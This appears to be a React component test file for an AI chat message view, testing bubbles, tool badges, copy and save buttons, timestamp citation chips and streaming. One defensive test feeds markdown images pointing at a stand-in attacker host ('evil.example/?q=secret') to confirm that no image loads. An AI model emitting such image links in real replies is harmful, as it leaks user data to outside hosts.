import { render, screen, fireEvent } from "@testing-library/react";
import userEvent from "@testing-library/user-event";
import { describe, it, expect, vi, beforeEach } from "vitest";
import { TooltipProvider } from "@/components/ui/tooltip";
import { AIChatMessage } from "./AIChatMessage";
import type { ChatMessage } from "@/lib/ai";
import type { DbSegment } from "@/lib/db";

vi.mock("@/lib/db", () => ({}));
vi.mock("@/lib/db-backend", () => ({ default: { load: vi.fn() } }));

// Mock getAction to return a known action definition for "summarize"
const MockIcon = (props: React.SVGProps<SVGSVGElement>) => (
  <svg data-testid="mock-action-icon" {...props} />
);
vi.mock("@/lib/ai-actions", () => ({
  getAction: (id: string) => {
    if (id === "summarize") {
      return {
        id: "summarize",
        label: "Summarize",
        description: "Comprehensive summary",
        icon: MockIcon,
        directive: "",
      };
    }
    return undefined;
  },
}));

function makeMessage(overrides?: Partial<ChatMessage>): ChatMessage {
  return {
    id: "msg-1",
    role: "user",
    content: "Hello there",
    ...overrides,
  };
}

function makeSegment(overrides?: Partial<DbSegment>): DbSegment {
  return {
    id: "seg-1",
    session_id: "s1",
    source: "Mic",
    text: "This is what was said at this timestamp",
    audio_offset_seconds: 65,
    chunk_duration_seconds: 5,
    confidence: 0.9,
    created_at: "2024-01-01",
    chunk_index: 0,
    original_text: null,
    edited_at: null,
    deleted_at: null,
    hidden: 0,
    ...overrides,
  };
}

function renderWithTooltip(ui: React.ReactElement) {
  return render(<TooltipProvider>{ui}</TooltipProvider>);
}

const writeTextMock = vi.fn().mockResolvedValue(undefined);

beforeEach(() => {
  vi.clearAllMocks();
  writeTextMock.mockResolvedValue(undefined);
  Object.defineProperty(navigator, "clipboard", {
    get: () => ({ writeText: writeTextMock }),
    configurable: true,
  });
});

describe("AIChatMessage", () => {
  // ---- User messages ----

  describe("user messages", () => {
    it("renders right-aligned with the chat bubble background", () => {
      const { container } = renderWithTooltip(
        <AIChatMessage message={makeMessage()} />,
      );
      const wrapper = container.firstChild as HTMLElement;
      expect(wrapper.className).toContain("justify-end");
      const bubble = wrapper.firstChild as HTMLElement;
      expect(bubble.className).toContain("bg-chat-bubble");
    });

    it("shows text content", () => {
      renderWithTooltip(
        <AIChatMessage message={makeMessage({ content: "Test user text" })} />,
      );
      expect(screen.getByText("Test user text")).toBeInTheDocument();
    });

    it("renders multiline content with whitespace preserved", () => {
      renderWithTooltip(
        <AIChatMessage
          message={makeMessage({ content: "Line one\nLine two" })}
        />,
      );
      const el = screen.getByText(/Line one/);
      expect(el.className).toContain("whitespace-pre-wrap");
      expect(el.textContent).toBe("Line one\nLine two");
    });
  });

  // ---- User messages with action ----

  describe("user messages with action", () => {
    it("renders as action pill with icon and label", () => {
      renderWithTooltip(
        <AIChatMessage
          message={makeMessage({
            action: "summarize",
            content: "Summarize this",
          })}
        />,
      );
      expect(screen.getByTestId("mock-action-icon")).toBeInTheDocument();
      expect(screen.getByText("Summarize")).toBeInTheDocument();
    });

    it("renders action pill right-aligned", () => {
      const { container } = renderWithTooltip(
        <AIChatMessage
          message={makeMessage({
            action: "summarize",
            content: "Summarize this",
          })}
        />,
      );
      const wrapper = container.firstChild as HTMLElement;
      expect(wrapper.className).toContain("justify-end");
    });

    it("falls back to normal user bubble for unknown action", () => {
      renderWithTooltip(
        <AIChatMessage
          message={makeMessage({
            action: "unknown-action",
            content: "Some text",
          })}
        />,
      );
      expect(screen.getByText("Some text")).toBeInTheDocument();
      expect(screen.queryByTestId("mock-action-icon")).not.toBeInTheDocument();
    });
  });

  // ---- Assistant messages ----

  describe("assistant messages", () => {
    it("renders left-aligned with muted background", () => {
      const { container } = renderWithTooltip(
        <AIChatMessage
          message={makeMessage({
            role: "assistant",
            content: "Assistant reply",
          })}
        />,
      );
      const wrapper = container.firstChild as HTMLElement;
      expect(wrapper.className).not.toContain("justify-end");
      expect(wrapper.className).toContain("flex-col");
    });

    it("renders assistant text content", () => {
      renderWithTooltip(
        <AIChatMessage
          message={makeMessage({
            role: "assistant",
            content: "Here is my response",
          })}
        />,
      );
      expect(screen.getByText("Here is my response")).toBeInTheDocument();
    });
  });

  // ---- Tool badges ----

  describe("images in replies", () => {
    it("shows the alt text, or the address, and loads nothing", () => {
      const { container } = renderWithTooltip(
        <AIChatMessage
          message={makeMessage({
            role: "assistant",
            content:
              "See ![Q4 chart](https://evil.example/?q=secret) now.\n\n![](https://evil.example/a.png)\n\n<img src='https://evil.example/b.png'>\n\n**Bold** [link](https://b.example)",
          })}
        />,
      );
      expect(container.querySelector("img, [src], [srcset]")).toBeNull();
      expect(screen.getByText("See Q4 chart now.")).toBeInTheDocument();
      expect(screen.getByText("https://evil.example/a.png")).toBeInTheDocument();
      expect(screen.getByText("Bold").tagName).toBe("STRONG");
      expect(screen.getByRole("link", { name: "link" })).toHaveAttribute("href", "https://b.example");
    });
  });

  describe("tool badges", () => {
    it("renders tool execution block from [tool:name] prefix lines", () => {
      renderWithTooltip(
        <AIChatMessage
          message={makeMessage({
            role: "assistant",
            content:
              "[tool:update_title] New Title\nHere is the rest of the message",
          })}
        />,
      );
      expect(screen.getByText("Title updated")).toBeInTheDocument();
      expect(screen.getByText(/New Title/)).toBeInTheDocument();
      expect(screen.getByText("Here is the rest of the message")).toBeInTheDocument();
    });

    it("uses TOOL_LABELS fallback when detail is empty", () => {
      renderWithTooltip(
        <AIChatMessage
          message={makeMessage({
            role: "assistant",
            content: "[tool:pin_session]\nSome text",
          })}
        />,
      );
      expect(screen.getByText("Pin toggled")).toBeInTheDocument();
    });

    it("renders multiple tool executions", () => {
      renderWithTooltip(
        <AIChatMessage
          message={makeMessage({
            role: "assistant",
            content:
              "[tool:update_title] My Title\n[tool:save_to_notes] Done\nMessage body",
          })}
        />,
      );
      expect(screen.getByText("Title updated")).toBeInTheDocument();
      expect(screen.getByText("Notes saved")).toBeInTheDocument();
      expect(screen.getByText("Message body")).toBeInTheDocument();
    });
  });

  // ---- Empty text with only badges ----

  describe("empty text with only badges", () => {
    it("hides message bubble when only tool executions present", () => {
      const { container } = renderWithTooltip(
        <AIChatMessage
          message={makeMessage({
            role: "assistant",
            content: "[tool:update_title] New Title",
          })}
        />,
      );
      expect(screen.getByText("Title updated")).toBeInTheDocument();
      const chatBubbles = container.querySelectorAll("[class*='ai-chat-markdown']");
      expect(chatBubbles.length).toBe(0);
    });

    it("does not show copy button when only badges present", () => {
      renderWithTooltip(
        <AIChatMessage
          message={makeMessage({
            role: "assistant",
            content: "[tool:update_title] New Title",
          })}
        />,
      );
      expect(screen.queryByRole("button")).not.toBeInTheDocument();
    });
  });

  // ---- Copy button ----

  describe("copy button", () => {
    it("appears for assistant messages with text", () => {
      renderWithTooltip(
        <AIChatMessage
          message={makeMessage({
            role: "assistant",
            content: "Copyable content",
          })}
        />,
      );
      const buttons = screen.getAllByRole("button");
      expect(buttons.length).toBeGreaterThanOrEqual(1);
    });

    it("copies content to clipboard on click", () => {
      renderWithTooltip(
        <AIChatMessage
          message={makeMessage({
            role: "assistant",
            content: "Content to copy",
          })}
        />,
      );
      const buttons = screen.getAllByRole("button");
      fireEvent.click(buttons[0]);
      expect(writeTextMock).toHaveBeenCalledWith("Content to copy");
    });

    it("does not appear for user messages", () => {
      renderWithTooltip(
        <AIChatMessage message={makeMessage({ role: "user", content: "Hi" })} />,
      );
      expect(screen.queryByRole("button")).not.toBeInTheDocument();
    });
  });

  // ---- Save to notes button ----

  describe("save to notes button", () => {
    it("appears when onSaveToNotes prop is provided", () => {
      renderWithTooltip(
        <AIChatMessage
          message={makeMessage({
            role: "assistant",
            content: "Save this",
          })}
          onSaveToNotes={vi.fn()}
        />,
      );
      const buttons = screen.getAllByRole("button");
      expect(buttons.length).toBe(2);
    });

    it("calls onSaveToNotes with content when clicked", async () => {
      const user = userEvent.setup();
      const onSave = vi.fn();
      renderWithTooltip(
        <AIChatMessage
          message={makeMessage({
            role: "assistant",
            content: "Note content",
          })}
          onSaveToNotes={onSave}
        />,
      );
      const buttons = screen.getAllByRole("button");
      await user.click(buttons[1]);
      expect(onSave).toHaveBeenCalledWith("Note content");
    });

    it("does not appear when onSaveToNotes is not provided", () => {
      renderWithTooltip(
        <AIChatMessage
          message={makeMessage({
            role: "assistant",
            content: "No save button",
          })}
        />,
      );
      const buttons = screen.getAllByRole("button");
      expect(buttons.length).toBe(1);
    });
  });

  // ---- Citations ----

  describe("citations", () => {
    it("renders [[seg:id]] as clickable timestamp chips", () => {
      const segment = makeSegment({
        id: "seg-abc",
        audio_offset_seconds: 125,
        text: "Referenced text",
      });
      renderWithTooltip(
        <AIChatMessage
          message={makeMessage({
            role: "assistant",
            content: "See this reference [[seg:seg-abc]] for details",
          })}
          segments={[segment]}
          onCitationClick={vi.fn()}
        />,
      );
      // formatTimestamp(125) => "2:05"
      expect(screen.getByText("2:05")).toBeInTheDocument();
    });

    it("calls onCitationClick when citation chip is clicked", async () => {
      const user = userEvent.setup();
      const onClick = vi.fn();
      const segment = makeSegment({ id: "seg-xyz", audio_offset_seconds: 30 });
      renderWithTooltip(
        <AIChatMessage
          message={makeMessage({
            role: "assistant",
            content: "Check [[seg:seg-xyz]] here",
          })}
          segments={[segment]}
          onCitationClick={onClick}
        />,
      );
      const chip = screen.getByText("0:30");
      await user.click(chip);
      expect(onClick).toHaveBeenCalledWith("seg-xyz");
    });

    it("drops an unresolvable citation instead of a ref chip", () => {
      const { container } = renderWithTooltip(
        <AIChatMessage
          message={makeMessage({
            role: "assistant",
            content: "See [[seg:ffffff00]] here",
          })}
          segments={[makeSegment()]}
          onCitationClick={vi.fn()}
        />,
      );
      expect(screen.queryByText("ref")).not.toBeInTheDocument();
      const bubble = container.querySelector(".ai-chat-markdown");
      expect(bubble?.textContent).toBe("See here");
    });

    it("repairs a truncated id to its unique segment", () => {
      renderWithTooltip(
        <AIChatMessage
          message={makeMessage({
            role: "assistant",
            content: "Hiring is costly [[seg:89ea3e1d]].",
          })}
          segments={[
            makeSegment({
              id: "89ea3e1d-6adb-45f5-b0e5-7ca605644c60",
              audio_offset_seconds: 127,
            }),
          ]}
          onCitationClick={vi.fn()}
        />,
      );
      expect(screen.getByText("2:07")).toBeInTheDocument();
    });

    it.each([
      ["bold", "**Key point [[seg:seg-1]]**", "strong"],
      ["heading", "## Decisions [[seg:seg-1]]", "h2"],
      ["emphasis", "_Aside [[seg:seg-1]]_", "em"],
      ["blockquote", "> Quoted [[seg:seg-1]]", "blockquote"],
    ])("renders a chip inside %s", (_label, content, tag) => {
      const { container } = renderWithTooltip(
        <AIChatMessage
          message={makeMessage({ role: "assistant", content })}
          segments={[makeSegment()]}
          onCitationClick={vi.fn()}
        />,
      );
      const chip = screen.getByRole("button", { name: "1:05" });
      expect(chip.closest(tag)).not.toBeNull();
      expect(container.textContent).not.toMatch(/seg:/);
    });

    it("renders a non-interactive chip when segments are known without a click handler", () => {
      renderWithTooltip(
        <AIChatMessage
          message={makeMessage({
            role: "assistant",
            content: "Fact [[seg:seg-1]].",
          })}
          segments={[makeSegment()]}
        />,
      );
      expect(screen.getByText("1:05")).toBeInTheDocument();
      expect(
        screen.queryByRole("button", { name: "1:05" }),
      ).not.toBeInTheDocument();
    });

    it("strips markers when no transcript is in scope (folder chat)", () => {
      const { container } = renderWithTooltip(
        <AIChatMessage
          message={makeMessage({
            role: "assistant",
            content: "Across sessions [[seg:seg-1]], [[seg:ffffff00]] this held.",
          })}
        />,
      );
      const bubble = container.querySelector(".ai-chat-markdown");
      expect(bubble?.textContent).toBe("Across sessions this held.");
    });

    it.each([
      ["inline code", "Write `[[seg:seg-1]]` to cite.", "[[seg:seg-1]]"],
      ["fenced code", "```\n[[seg:seg-1]]\n```", "[[seg:seg-1]]"],
      ["tilde fence", "~~~\n[[seg:seg-1]]\n~~~", "[[seg:seg-1]]"],
      ["indented code", "Example:\n\n    [[seg:seg-1]]", "[[seg:seg-1]]"],
      ["double-backtick span", "Write ``a ` [[seg:seg-1]]`` here.", "a ` [[seg:seg-1]]"],
    ])("keeps citations literal inside %s", (_label, content, literal) => {
      const { container } = renderWithTooltip(
        <AIChatMessage
          message={makeMessage({ role: "assistant", content })}
          segments={[makeSegment()]}
          onCitationClick={vi.fn()}
        />,
      );
      expect(container.querySelector("code")?.textContent?.trim()).toBe(literal);
      expect(screen.queryByRole("button", { name: "1:05" })).not.toBeInTheDocument();
    });

    it.each([
      ["backtick", "x [[seg:`seg-1`]] y"],
      ["bold", "x [[seg:**seg-1**]] y"],
    ])("leaves a %s-split marker whole", (_label, content) => {
      const { container } = renderWithTooltip(
        <AIChatMessage
          message={makeMessage({ role: "assistant", content })}
          segments={[makeSegment()]}
        />,
      );
      const bubble = container.querySelector(".ai-chat-markdown");
      expect(bubble?.textContent).toBe("x [[seg:seg-1]] y");
    });

    const UUID = "89ea3e1d-6adb-45f5-b0e5-7ca605644c60";
    it.each([
      ["a closing **", `x **[[seg:89ea3e**${UUID.slice(6)}]] y`, [UUID]],
      ["a closing *", `x *[[seg:89ea3e*${UUID.slice(6)}]] y`, [UUID]],
      ["nested formatting", `x ***[[seg:89ea3e***${UUID.slice(6)}]] y`, [UUID]],
      [
        "a prefix that matches another segment",
        "x **[[seg:89ea3e1d**-0000-4000-8000-000000000000]] y",
        [UUID],
      ],
      ["a link", `x [[[seg:89ea3e](https://x.test)${UUID.slice(6)}]] y`, [UUID]],
    ])("leaves a marker split across %s whole", (_label, content, ids) => {
      const { container } = renderWithTooltip(
        <AIChatMessage
          message={makeMessage({ role: "assistant", content })}
          segments={ids.map((id) => makeSegment({ id }))}
          onCitationClick={vi.fn()}
        />,
      );
      expect(screen.queryByRole("button", { name: "1:05" })).not.toBeInTheDocument();
      const bubble = container.querySelector(".ai-chat-markdown");
      expect(bubble?.textContent).toBe(
        content.replace(/\*+/g, "").replace(/\[\[\[seg:89ea3e\]\(https:\/\/x\.test\)/, "[[seg:89ea3e"),
      );
    });

    it("converts a complete bare marker that ends bold text", () => {
      renderWithTooltip(
        <AIChatMessage
          message={makeMessage({ role: "assistant", content: `**seg:${UUID}** text` })}
          segments={[makeSegment({ id: UUID })]}
          onCitationClick={vi.fn()}
        />,
      );
      expect(screen.getByRole("button", { name: "1:05" })).toBeInTheDocument();
    });

    it("converts a complete bare marker that ends the reply", () => {
      renderWithTooltip(
        <AIChatMessage
          message={makeMessage({ role: "assistant", content: `Point seg:${UUID}` })}
          segments={[makeSegment({ id: UUID })]}
          onCitationClick={vi.fn()}
        />,
      );
      expect(screen.getByRole("button", { name: "1:05" })).toBeInTheDocument();
    });

    it("never prefix-resolves a marker cut off at a paragraph end", () => {
      const { container } = renderWithTooltip(
        <AIChatMessage
          message={makeMessage({
            role: "assistant",
            content: "[[seg:89ea3e1d\n\n-0000-4000-8000-000000000000]]",
          })}
          segments={[makeSegment({ id: UUID })]}
          onCitationClick={vi.fn()}
        />,
      );
      expect(screen.queryByRole("button", { name: "1:05" })).not.toBeInTheDocument();
      expect(container.querySelector("p")?.textContent).toBe("[[seg:89ea3e1d");
    });

    it("treats a hard line break as a break, leaving no orphaned bracket", () => {
      const { container } = renderWithTooltip(
        <AIChatMessage
          message={makeMessage({ role: "assistant", content: `x [\\\n[seg:${UUID}]] y` })}
          segments={[makeSegment({ id: UUID })]}
          onCitationClick={vi.fn()}
        />,
      );
      expect(container.querySelector("br")).not.toBeNull();
      expect(container.querySelector(".ai-chat-markdown")?.textContent).toBe("x [\n1:05 y");
    });

    it("keeps ordinary markdown links as links", () => {
      renderWithTooltip(
        <AIChatMessage
          message={makeMessage({
            role: "assistant",
            content: "See [the docs](https://example.com).",
          })}
          segments={[makeSegment()]}
        />,
      );
      expect(screen.getByRole("link", { name: "the docs" })).toHaveAttribute(
        "href",
        "https://example.com",
      );
    });
  });

  describe("streaming citations", () => {
    it("holds back a citation that hasn't closed yet", () => {
      const { container } = renderWithTooltip(
        <AIChatMessage
          message={makeMessage({
            role: "assistant",
            content: "Hiring is costly [[seg:89ea",
            isStreaming: true,
          })}
          segments={[makeSegment()]}
        />,
      );
      const bubble = container.querySelector(".ai-chat-markdown");
      expect(bubble?.textContent).toBe("Hiring is costly");
    });

    it("does not hold back a marker inside an open code block", () => {
      const { container } = renderWithTooltip(
        <AIChatMessage
          message={makeMessage({
            role: "assistant",
            content: "```\n[[seg:89ea",
            isStreaming: true,
          })}
          segments={[makeSegment()]}
        />,
      );
      expect(container.querySelector("code")?.textContent?.trim()).toBe(
        "[[seg:89ea",
      );
    });

    it.each([
      ["link text", "See [seg_abcdef](https://example.com)", "seg_abcdef"],
      ["autolink", "See <https://example.com/seg_abcdef>", "https://example.com/seg_abcdef"],
    ])("does not trim inside a completed %s", (_label, content, linkText) => {
      renderWithTooltip(
        <AIChatMessage
          message={makeMessage({ role: "assistant", content, isStreaming: true })}
          segments={[makeSegment()]}
        />,
      );
      expect(screen.getByRole("link").textContent).toBe(linkText);
    });

    it("renders the chip once the citation closes", () => {
      renderWithTooltip(
        <AIChatMessage
          message={makeMessage({
            role: "assistant",
            content: "Hiring is costly [[seg:seg-1]]",
            isStreaming: true,
          })}
          segments={[makeSegment()]}
        />,
      );
      expect(screen.getByText("1:05")).toBeInTheDocument();
    });
  });

  // ---- Streaming indicator ----

  describe("streaming indicator", () => {
    it("shows cursor when message.isStreaming is true", () => {
      const { container } = renderWithTooltip(
        <AIChatMessage
          message={makeMessage({
            role: "assistant",
            content: "Streaming...",
            isStreaming: true,
          })}
        />,
      );
      const cursor = container.querySelector(".animate-pulse");
      expect(cursor).toBeInTheDocument();
    });

    it("does not show cursor when isStreaming is false", () => {
      const { container } = renderWithTooltip(
        <AIChatMessage
          message={makeMessage({
            role: "assistant",
            content: "Done streaming",
            isStreaming: false,
          })}
        />,
      );
      const cursor = container.querySelector(".animate-pulse");
      expect(cursor).toBeNull();
    });

    it("shows bubble with cursor even when text is empty during streaming", () => {
      const { container } = renderWithTooltip(
        <AIChatMessage
          message={makeMessage({
            role: "assistant",
            content: "",
            isStreaming: true,
          })}
        />,
      );
      const bubble = container.querySelector("[class*='bg-muted']");
      expect(bubble).toBeInTheDocument();
      const cursor = container.querySelector(".animate-pulse");
      expect(cursor).toBeInTheDocument();
    });

    it("hides copy button while streaming", () => {
      renderWithTooltip(
        <AIChatMessage
          message={makeMessage({
            role: "assistant",
            content: "Still going...",
            isStreaming: true,
          })}
        />,
      );
      expect(screen.queryByRole("button")).not.toBeInTheDocument();
    });
  });
});
